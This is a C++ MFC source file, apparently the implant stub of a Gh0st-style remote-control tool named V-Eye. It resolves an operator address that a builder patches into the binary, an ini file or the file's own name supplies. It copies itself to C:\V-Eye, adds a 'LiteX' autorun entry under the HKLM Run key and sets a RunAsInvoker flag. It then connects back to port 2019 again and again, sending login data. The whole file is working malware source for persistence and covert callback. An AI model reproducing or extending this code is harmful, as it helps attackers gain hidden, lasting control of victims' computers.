
// Server.cpp : 定义应用程序的类行为。
//

#include "stdafx.h"
#include "Server.h"
#include "ServerDlg.h"

#include "KernelManager.h"
#include "Login.h"
#include <shellapi.h>
#include <direct.h>


#pragma comment(lib,"wininet.lib")
#pragma comment(lib, "vfw32.lib")

BOOL    bisUnInstall = FALSE;

#ifdef _DEBUG
#define new DEBUG_NEW
#endif



// 上线地址内嵌占位：生成端原地覆写，填充位用 '0' 占满，未覆写时会被截断
static char g_szEmbeddedAddr[64] = "@IPADDR@00000000000000000000000000000000";

static BOOL ResolveAddr(CString &strAddr);

// 取自身文件名（不含路径）
static void SelfName(LPTSTR pszOut, int nLen)
{
	TCHAR szPath[MAX_PATH] = {0};
	GetModuleFileName(NULL, szPath, MAX_PATH);
	LPTSTR p = _tcsrchr(szPath, _T('\\'));
	lstrcpyn(pszOut, p ? p + 1 : szPath, nLen);
}

// 判断是否像上线地址（IP 或域名），用于过滤文件名解析出的垃圾值
static BOOL LooksLikeAddr(LPCTSTR psz)
{
	if (psz == NULL) return FALSE;
	int n = lstrlen(psz);
	if (n <= 0 || n > 255) return FALSE;

	BOOL bDot = FALSE;
	for (int i = 0; i < n; i++)
	{
		TCHAR c = psz[i];
		if (c == _T('.')) { bDot = TRUE; continue; }
		if ((c >= _T('0') && c <= _T('9')) ||
			(c >= _T('a') && c <= _T('z')) ||
			(c >= _T('A') && c <= _T('Z')) ||
			c == _T('-')) continue;
		return FALSE;
	}
	return bDot;
}

// 地址取值顺序：ini（手工配置） > 包内内嵌 > 文件名反推 > 本机回环
// 返回 TRUE 表示地址来自 ini，其余来源返回 FALSE（调用方据此回写 ini）
static BOOL ResolveAddr(CString &strAddr)
{
	TCHAR szIni[MAX_PATH] = {0};
	GetPrivateProfileString(_T("Login"),_T("IPAddr"),_T(""),szIni,MAX_PATH,_T("C:\\V-Eye\\V-Eye.ini"));
	strAddr = szIni;
	strAddr.Trim();

	if (LooksLikeAddr(strAddr))
		return TRUE;

	// 内嵌值：以 0 字节结尾；未覆写时是 "@IPADDR@..."，遇 '@' 也算结束
	CString strCut;
	for (int i = 0; i < (int)sizeof(g_szEmbeddedAddr); i++)
	{
		char c = g_szEmbeddedAddr[i];
		if (c == 0 || c == '@') break;
		if ((c >= '0' && c <= '9') || (c >= 'a' && c <= 'z') ||
			(c >= 'A' && c <= 'Z') || c == '.' || c == '-')
			strCut += (TCHAR)c;
		else
			break;
	}
	if (LooksLikeAddr(strCut))
	{
		strAddr = strCut;
		return FALSE;
	}

	// 兼容原版命名 Install_<IP>_v1.exe：取 l 与 v 之间的部分
	TCHAR szName[MAX_PATH] = {0};
	SelfName(szName, MAX_PATH);
	CString strName = szName;
	int a = strName.ReverseFind('l');
	int b = strName.ReverseFind('v');
	CString strFromName = strName.Mid(a + 2, b - a - 3);
	if (LooksLikeAddr(strFromName))
	{
		strAddr = strFromName;
		return FALSE;
	}

	// 仍然无效就用本机回环，保证能起来而不是静默空转
	strAddr = _T("127.0.0.1");
	return FALSE;
}


int main()
{
	CString strAddr;
	ResolveAddr(strAddr);

	// 互斥 上线地址
	HANDLE m_hMutex = CreateMutex(NULL, FALSE, strAddr);
	if (m_hMutex && GetLastError() == ERROR_ALREADY_EXISTS)
	{
		ReleaseMutex(m_hMutex);
		CloseHandle(m_hMutex);
		return 0;
	}

	CClientSocket SocketClient;
	int     nSleep = 0;
	bool	bBreakError = false;
	while (1)
	{
		if (bBreakError != false)
		{
			nSleep = rand();
			Sleep(nSleep % 120000);
		}
		if(bisUnInstall)
		{
			SocketClient.Disconnect();
			break;
		}

		char	lpszHost[256]={0};
		UINT  	dwPort = 0;

    	dwPort = 2019;
		strcat(lpszHost,strAddr);

		if(strcmp(lpszHost,"") == 0)
		{
			bBreakError = true;
			continue;
		}

		DWORD dwTickCount = GetTickCount();
		if (!SocketClient.Connect(lpszHost, dwPort))
		{
			bBreakError = true;
			continue;
		}

		DWORD upTickCount = GetTickCount()-dwTickCount;
		CKernelManager	manager(&SocketClient,lpszHost,dwPort);

		SocketClient.SetManagerCallBack(&manager);

		if(SendLoginInfo(&SocketClient,upTickCount) <= 0)
		{
			SocketClient.Disconnect();
			bBreakError = true;
			continue;
		}

		DWORD	dwIOCPEvent;

		do
		{
			dwIOCPEvent = WaitForSingleObject(
				SocketClient.m_hEvent,
				100);
			Sleep(500);
		} while( dwIOCPEvent != WAIT_OBJECT_0 && !bisUnInstall);

		if(bisUnInstall)
		{
			SocketClient.Disconnect();
			break;
		}
	}

	return 0;
}


DWORD __stdcall MainThread()
{	
	HANDLE hThread = MyCreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)main, NULL, 0, NULL);
	WaitForSingleObject(hThread, INFINITE);
	CloseHandle(hThread);
	return 1;
}


// CServerApp

BEGIN_MESSAGE_MAP(CServerApp, CWinAppEx)
	ON_COMMAND(ID_HELP, &CWinApp::OnHelp)
END_MESSAGE_MAP()


// CServerApp 构造

CServerApp::CServerApp()
{
	// TODO: 在此处添加构造代码，
	// 将所有重要的初始化放置在 InitInstance 中
}


// 唯一的一个 CServerApp 对象

CServerApp theApp;


BOOL IsPathExist(const CString & csPath)
{
	WIN32_FILE_ATTRIBUTE_DATA attrs = { 0 };
	return 0 != GetFileAttributesEx(csPath, GetFileExInfoStandard, &attrs);
}

#include "MainDlg.h"
#include "resource.h"
// CServerApp 初始化
BOOL CServerApp::InitInstance()
{
	CString strName = AfxGetApp()->m_pszAppName;

	if (strName.Find(_T("v1")) != -1)//带界面安装
	{
		CMainDlg dlg;
		dlg.DoModal();
	}

	_mkdir(_T("C:\\V-Eye"));//创建目录

	// 地址不来自 ini 时才回写，避免冲掉手工配置
	CString strIP;
	if (!ResolveAddr(strIP))
	{
	    WritePrivateProfileString(_T("Login"),_T("IPAddr"),strIP, _T("C:\\V-Eye\\V-Eye.ini"));//写入上线地址
	}

	if(IsPathExist(_T("C:\\V-Eye\\V-Eye.ini")))
	{
		char szRun[MAX_PATH]=_T("C:\\V-Eye\\V-Eye.exe");
		char szPath[MAX_PATH]={0};
		GetModuleFileName(NULL,szPath,sizeof(szPath));
		MoveFile(szPath,szRun);

		char strSubKey[MAX_PATH] = _T("Software\\Microsoft\\Windows\\CurrentVersion\\Run");
		WriteRegEx(HKEY_LOCAL_MACHINE, strSubKey, _T("LiteX"), REG_SZ, szRun, lstrlen(szRun), 1);	

		char strSubKey1[MAX_PATH] = _T("Software\\Microsoft\\Windows NT\\CurrentVersion\\AppCompatFlags\\Layers");
		char strKey[MAX_PATH] = _T("RunAsInvoker");
		WriteRegEx(HKEY_CURRENT_USER, strSubKey1, szRun, REG_SZ, strKey, lstrlen(strKey), 1);	
	}

	MainThread();

	return FALSE;
}
